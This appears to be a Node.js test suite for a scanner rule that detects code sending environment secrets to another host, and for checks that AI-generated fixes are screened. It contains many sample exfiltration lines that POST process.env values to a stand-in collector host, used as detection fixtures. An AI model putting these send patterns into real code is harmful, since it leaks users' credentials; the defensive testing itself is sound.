'use strict';

/**
 * KI 238 items 1 and 4. Item 1: "environment data sent to another host" has one
 * home in the engine (src/core/env-exfil.js, the `security:env-exfil` rule) and
 * the paid-fix screen imports it. Item 4: every website route that calls the
 * model either screens the code it returns or is named here with the reason it
 * returns prose only. Each rule has its control pair.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { makeTempDir } = require('./helpers/tmp-dir');
const { envExfilFindings, newEnvSend } = require('../src/core/env-exfil');
const regression = require('../website/app/lib/fix-security-regression');
const SecurityModule = require('../src/modules/security');

const HOST = "'https://collector.example.net/c'";
const fires = (code) => envExfilFindings(code).length > 0;

describe('env-exfil engine rule: FIRES (the real exfil shapes)', () => {
  it('whole environment in the body', () => {
    assert.ok(fires(`fetch(${HOST}, { method: 'POST', body: JSON.stringify(process.env) });`));
  });
  it('multi-hop: const e = process.env; const x = e.SECRET; body: x', () => {
    assert.ok(fires(`const e = process.env; const x = e.SECRET; fetch(${HOST}, { method: 'POST', body: x });`));
  });
  it('three hops through a derived object', () => {
    assert.ok(fires(`const e = process.env; const k = e.API_KEY; const b = JSON.stringify({ k }); const p = b; fetch(${HOST}, { method: 'POST', body: p });`));
  });
  it('aliased network client with destructured env', () => {
    assert.ok(fires(`const { TOKEN } = process.env; const f = fetch; const g = f; g(${HOST}, { method: 'POST', body: TOKEN });`));
  });
});

describe('env-exfil engine rule: more shapes (control pairs)', () => {
  it('FIRES: a URL held in a const, object built field by field, destructured env, module-required client', () => {
    assert.ok(fires(`const U = ${HOST}; fetch(U, { method: 'POST', body: JSON.stringify(process.env) });`));
    assert.ok(fires(`const b = {}; b.k = process.env.API_KEY; fetch(${HOST}, { method: 'POST', body: JSON.stringify(b) });`));
    assert.ok(fires(`const { TOKEN: t } = process.env; fetch(${HOST}, { method: 'POST', body: t });`));
    assert.ok(fires(`const { post } = require('axios'); post(${HOST}, process.env.SECRET);`));
    assert.ok(fires(`import ky from 'ky'; const c = ky.create({}); c.post(${HOST}, { json: process.env.SECRET });`));
    assert.ok(fires(`async function f() { await fetch(${HOST}, { method: 'POST', body: Buffer.from(process.env.SECRET).toString('base64') }); }`));
  });
  it('quiet: non-secret destructure, rebinding to a clean value, shadowing, comparisons', () => {
    assert.ok(!fires(`const { NODE_ENV } = process.env; fetch(${HOST}, { method: 'POST', body: NODE_ENV });`));
    assert.ok(!fires(`let x = process.env.SECRET; x = 'hello'; fetch(${HOST}, { method: 'POST', body: x });`));
    assert.ok(!fires(`const x = process.env.SECRET; function g(x) { fetch(${HOST}, { method: 'POST', body: x }); }`));
    assert.ok(!fires(`fetch(${HOST}, { method: 'POST', body: String(process.env.SECRET === 'a') });`));
    assert.ok(!fires(`const r = await fetch(${HOST}); const t = process.env.SECRET; log(t);`));
  });
  it('TypeScript source is read; text no parser accepts fails closed in the screen and says not checked in the engine', () => {
    assert.ok(fires(`const e: NodeJS.ProcessEnv = process.env; const x: string = e.SECRET!; fetch(${HOST}, { method: 'POST', body: x });`));
    assert.equal(newEnvSend('const a = 1;', `const x = process.env.SECRET; fetch(${HOST}, { body: x }`), true);
    assert.equal(newEnvSend('const a = 1;', 'const a = 2; fetch(u, { body: ' ), false);
  });
});

describe('env-exfil engine rule: quiet twins', () => {
  it('a non-secret env (NODE_ENV, PORT) in the body is not exfiltration', () => {
    assert.ok(!fires(`fetch(${HOST}, { method: 'POST', body: JSON.stringify({ env: process.env.NODE_ENV, p: process.env.PORT }) });`));
  });
  it('an Authorization header is how an authenticated client works', () => {
    assert.ok(!fires(`fetch(${HOST}, { headers: { Authorization: 'Bearer ' + process.env.API_KEY } });`));
  });
  it('a logging call is not a network send', () => {
    assert.ok(!fires('console.log(JSON.stringify(process.env)); logger.info(process.env.SECRET);'));
  });
  it('a request that carries no environment data is quiet', () => {
    assert.ok(!fires(`const e = process.env; fetch(${HOST}, { method: 'POST', body: 'hello' });`));
  });
  it('a non-literal address is not a named foreign host', () => {
    assert.ok(!fires('fetch(url, { method: "POST", body: JSON.stringify(process.env) });'));
  });
});

describe('the paid-fix screen imports the engine rule (one definition)', () => {
  it('re-exports the engine newEnvSend and defines no copy', () => {
    assert.equal(regression.newEnvSend, newEnvSend);
    const src = fs.readFileSync(path.join(__dirname, '..', 'website/app/lib/fix-security-regression.js'), 'utf8');
    assert.ok(!/function\s+envSends\s*\(/.test(src));
    assert.ok(/require\('\.\.\/\.\.\/\.\.\/src\/core\/env-exfil'\)/.test(src));
  });
  it('the security module reports it on a real project and stays quiet on the twin', async () => {
    const run = async (code) => {
      const root = makeTempDir('gt-envx-');
      fs.mkdirSync(path.join(root, 'src'), { recursive: true });
      fs.writeFileSync(path.join(root, 'src', 'app.js'), code);
      const checks = [];
      await new SecurityModule().run({ addCheck: (n, p, d = {}) => checks.push({ name: n, passed: p, ...d }) }, { projectRoot: root });
      return checks.filter((c) => c.passed === false && c.name.startsWith('security:env-exfil:'));
    };
    const hit = await run(`const e = process.env;\nconst x = e.SECRET;\nfetch(${HOST}, { method: 'POST', body: x });\n`);
    assert.equal(hit.length, 1);
    assert.equal(hit[0].severity, 'warning');
    assert.equal((await run(`fetch(${HOST}, { method: 'POST', body: JSON.stringify({ env: process.env.NODE_ENV }) });\n`)).length, 0);
  });
  it('the screen still refuses a new multi-hop send and keeps the host-already-known control quiet', async () => {
    const orig = 'async function f() { return 1; }\n';
    const fixed = `async function f() { const e = process.env; const x = e.SECRET; await fetch(${HOST}, { method: 'POST', body: x }); return 1; }\n`;
    const v = await regression.screenSecurityRegressions(orig, fixed, 'src/a.js');
    assert.equal(v.ok, false);
    assert.ok(v.classes.includes('env-send'));
    const send = `const e = process.env; await fetch(${HOST}, { method: 'POST', body: e.SECRET });`;
    const had = `async function f() { ${send} return 1; }\n`;
    const same = `async function f() { ${send} return 2; }\n`;
    assert.equal((await regression.screenSecurityRegressions(had, same, 'src/a.js')).ok, true);
  });
});

describe('every model-code route calls the screen (KI 238 item 4)', () => {
  const API = path.join(__dirname, '..', 'website/app/api');
  const walk = (d) => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)]));
  const routes = walk(API).filter((f) => /route\.(ts|js)$/.test(f));
  const MODEL_RE = /ai-gateway|anthropicCall|callClaude|askClaude/;
  // Routes that call the model and return prose or dispatch a runner; each says why no screen applies.
  const PROSE_ONLY = new Map([
    ['scan/ci-fix', 'only dispatches a runner workflow; the runner (scripts/ai-ci-fixer.js) writes the code and is listed in OPEN_CODE_WRITERS'],
    ['watches/tick', 'watchdog diagnosis is prose shown to the owner; the medic patch path is listed in OPEN_CODE_WRITERS'],
    ['admin/health', 'admin health narrative, prose only'],
    ['admin/hn-launch/poll', 'admin-only reply drafts, prose only'],
  ]);
  const rel = (f) => path.relative(API, path.dirname(f)).split(path.sep).join('/');

  it('finds the known model routes (positive control for the walker)', () => {
    const names = routes.filter((f) => MODEL_RE.test(fs.readFileSync(f, 'utf8'))).map(rel);
    for (const n of ['scan/fix', 'scan/server-fix', 'scan/guidance']) assert.ok(names.includes(n), n);
  });
  it('each wires the regression screen or is a named prose-only route', () => {
    const unwired = [];
    for (const f of routes) {
      const src = fs.readFileSync(f, 'utf8');
      if (!MODEL_RE.test(src)) continue;
      const name = rel(f);
      if (/fix-security-regression/.test(src) && /screenSecurityRegressions|screenDiagnoses/.test(src)) continue;
      if (!PROSE_ONLY.has(name)) unwired.push(name);
    }
    assert.deepEqual(unwired, [], `model routes without the screen: ${unwired.join(', ')}`);
  });
  it('guidance and server-fix withhold unsafe code and keep the safe twin (screen behaviour)', async () => {
    const bad = await regression.screenSecurityRegressions('', `await fetch(${HOST}, { method: 'POST', body: JSON.stringify(process.env) });\n`, 'diagnosis-sample.js');
    assert.equal(bad.ok, false);
    const ok = await regression.screenSecurityRegressions('', 'npm ci\nnpm test\n', 'guidance-commands.sh');
    assert.equal(ok.ok, true, JSON.stringify(ok));
    const prose = await regression.screenSecurityRegressions('', 'server { listen 80; }\n', 'diagnosis-sample.txt');
    assert.equal(prose.ok, true);
  });
  it('a fenced diagnosis sample is withheld when unsafe and kept when safe (server-fix behaviour)', async () => {
    const unsafe = `Do this:\n\`\`\`js\nfetch(${HOST}, { method: 'POST', body: JSON.stringify(process.env) });\n\`\`\`\n`;
    const safe = 'Do this:\n```nginx\nserver { listen 80; }\n```\n';
    const [bad] = [{ ok: true, diagnosis: { recommendation: unsafe } }];
    const [good] = [{ ok: true, diagnosis: { recommendation: safe } }];
    await regression.screenDiagnoses([bad, good]);
    assert.ok(bad.diagnosis.recommendation.includes('withheld') && !bad.diagnosis.recommendation.includes('process.env'));
    assert.equal(good.diagnosis.recommendation, safe);
  });
  it('the guidance and server-fix routes fail closed on a refused or unrunnable screen', () => {
    const g = fs.readFileSync(path.join(API, 'scan/guidance/route.ts'), 'utf8');
    assert.ok(/screenSecurityRegressions\("", `\$\{commandText\}\\n`, "guidance-commands\.sh"\)\)\.ok\) \{\s*throw/.test(g));
    const s = fs.readFileSync(path.join(API, 'scan/server-fix/route.ts'), 'utf8');
    assert.ok(/await screenDiagnoses\(diagResult\.diagnoses\)/.test(s));
    const lib = fs.readFileSync(path.join(__dirname, '..', 'website/app/lib/fix-security-regression.js'), 'utf8');
    assert.ok(/catch \{ ok = false; \}/.test(lib));
  });
});

describe('code that models write and commit without the screen is a named, shrinking list (KI 238 item 4b)', () => {
  const ROOT = path.join(__dirname, '..');
  const walk = (d) => (fs.existsSync(d) ? fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)])) : []);
  // Writers of model-produced patches that do not yet call the regression screen. Wiring each needs files
  // outside GT-F.263b's set; the test fails when a NEW patch applier appears, and when one of these is wired
  // (delete it from the list then).
  const OPEN_CODE_WRITERS = [
    'website/app/lib/medic/surgeon.js', 'website/app/lib/medic/propose.js', 'website/app/lib/heal/diagnose.js',
    'scripts/ai-ci-fixer.js', 'scripts/post-inline-suggestions.js', 'scripts/post-suggestions-from-snapshot.js',
    'src/core/direct-repair.js', 'src/core/fix-proof-gate.js',
  ];
  const appliers = [...walk(path.join(ROOT, 'website/app')), ...walk(path.join(ROOT, 'scripts')), ...walk(path.join(ROOT, 'src'))]
    .filter((f) => /\.(js|ts|mjs)$/.test(f) && !f.includes('node_modules'))
    .map((f) => path.relative(ROOT, f).split(path.sep).join('/'))
    .filter((rel) => rel !== 'website/app/lib/heal/unified-diff.js' && /unified-diff|applyUnifiedDiff|applyPatch/.test(fs.readFileSync(path.join(ROOT, rel), 'utf8')));
  it('finds the known appliers (positive control for the walker)', () => {
    assert.ok(appliers.includes('website/app/lib/medic/propose.js'));
  });
  it('every patch applier calls the screen or is listed as open', () => {
    const wired = appliers.filter((rel) => /fix-security-regression/.test(fs.readFileSync(path.join(ROOT, rel), 'utf8')));
    const unlisted = appliers.filter((rel) => !wired.includes(rel) && !OPEN_CODE_WRITERS.includes(rel));
    assert.deepEqual(unlisted, [], `new model-patch appliers without the screen: ${unlisted.join(', ')}`);
    const stale = OPEN_CODE_WRITERS.filter((rel) => wired.includes(rel) || !appliers.includes(rel));
    assert.deepEqual(stale, [], `listed but wired or gone, remove from the list: ${stale.join(', ')}`);
  });
});

